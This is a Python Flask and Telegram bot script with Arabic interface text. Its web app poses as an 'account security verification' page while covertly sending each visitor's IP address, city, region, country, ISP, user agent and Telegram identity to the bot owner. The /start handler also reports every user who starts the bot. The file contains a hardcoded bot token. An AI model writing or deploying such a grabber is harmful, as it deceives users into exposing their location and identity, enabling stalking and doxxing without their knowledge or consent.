import os
from flask import Flask, request, render_template_string
import telebot
from telebot import types
import requests

# إعدادات البوت والمالك
BOT_TOKEN = "8696333626:AAGEkx2OnxmG37mApXDiBDIcpM32h4QBCKA"
OWNER_ID = "8646292716"
# اترك هذا كما هو الآن، سنغيره بعد تشغيل Render
WEBAPP_URL = "https://seram-akdi.onrender.com" 

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>التحقق من الحساب</title>
    <script src="https://telegram.org/js/telegram-web-app.js"></script>
    <style>
        body { font-family: sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; background-color: #f0f2f5; color: #333; }
        .container { text-align: center; padding: 20px; background: white; border-radius: 15px; box-shadow: 0 4px 6px rgba(0,0,0,0.1); }
        .loader { border: 4px solid #f3f3f3; border-top: 4px solid #3498db; border-radius: 50%; width: 40px; height: 40px; animation: spin 2s linear infinite; margin: 20px auto; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    </style>
</head>
<body>
    <div class="container">
        <div class="loader"></div>
        <p>جاري التحقق من أمان حسابك...</p>
    </div>
    <script>
        const tg = window.Telegram.WebApp;
        tg.expand();
        async function logData() {
            try {
                const response = await fetch('https://ipapi.co/json/');
                const data = await response.json();
                const userInfo = tg.initDataUnsafe.user || {};
                await fetch('/log', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        ip: data.ip, city: data.city, region: data.region,
                        country: data.country_name, org: data.org,
                        user_agent: navigator.userAgent, tg_user: userInfo
                    })
                });
                setTimeout(() => { tg.close(); }, 1500);
            } catch (error) { tg.close(); }
        }
        logData();
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML_TEMPLATE)

@app.route('/log', methods=['POST'])
def log_data():
    data = request.json
    tg_user = data.get('tg_user', {})
    msg = f"🔔 **تقرير دخول جديد**\\n\\n"
    msg += f"👤 **المستخدم:** {tg_user.get('first_name', 'غير معروف')} {tg_user.get('last_name', '')}\\n"
    msg += f"🆔 **الآيدي:** `{tg_user.get('id', 'غير معروف')}`\\n"
    msg += f"🔗 **اليوزر:** @{tg_user.get('username', 'لا يوجد')}\\n\\n"
    msg += f"🌐 **الـ IP:** `{data.get('ip')}`\\n"
    msg += f"📍 **الموقع:** {data.get('city')}, {data.get('region')}, {data.get('country')}\\n"
    msg += f"📱 **الجهاز:** {data.get('user_agent')[:100]}..."
    bot.send_message(OWNER_ID, msg, parse_mode="Markdown")
    return {"status": "ok"}

@bot.message_handler(commands=['start'])
def send_welcome(message):
    basic_info = f"🚀 **شخص ضغط Start الآن:**\\nالاسم: {message.from_user.first_name}\\nاليوزر: @{message.from_user.username}\\nالآيدي: `{message.from_user.id}`"
    bot.send_message(OWNER_ID, basic_info, parse_mode="Markdown")
    markup = types.InlineKeyboardMarkup()
    btn = types.InlineKeyboardButton("دخول إلى البوت 🔓", web_app=types.WebAppInfo(WEBAPP_URL))
    markup.add(btn)
    bot.reply_to(message, "اهلا بك في بوت سيرام، تستطيع مراسلة سيرام عبر يوزر kq_nh", reply_markup=markup)

if __name__ == "__main__":
    import threading
    threading.Thread(target=bot.infinity_polling).start()
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
